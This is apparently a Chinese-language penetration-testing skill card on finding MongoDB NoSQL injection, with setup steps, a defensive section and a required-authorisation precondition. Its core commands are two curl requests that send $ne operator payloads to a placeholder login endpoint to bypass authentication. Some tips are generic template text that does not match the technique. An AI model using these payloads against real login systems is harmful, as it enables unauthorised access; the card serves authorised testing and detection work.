---
title: "NoSQL 注入（MongoDB）"
severity: high
product: ""
versions: ""
ports: ""
keywords: "nosql,注入,mongodb,next-gen,appsec,nosql-injection-detect,md,｜web应用安全·发现阶段｜nosql,——,发现与判定要点"
entry: "- 探测输出覆盖全部入口点，未发现处也记录『已检查』"
verified: false
sources: "HACKSEEK · next-gen/appsec/nosql-injection-detect.md"
---

# NoSQL 注入（MongoDB）

> 域：Web应用安全 · 阶段：发现 · 难度：进阶
> 定位：NoSQL 注入（MongoDB） —— 发现与判定要点

## 目标与场景
$where/$ne 操作符注入绕过认证或拖库：JSON 与 URL 两种注入位都要测。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
# 登录注入（$ne 绕过）
curl -s -H 'Content-Type: application/json' -d '{"user":{"$ne":""},"pass":{"$ne":""}}' http://target/login
curl -s 'http://target/login?user[$ne]=&pass[$ne]='
```

## 验证方法
- 探测输出覆盖全部入口点，未发现处也记录『已检查』

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：nosql-injection
- 用 skill_search 检索：web
- 用 skill_search 检索：检测
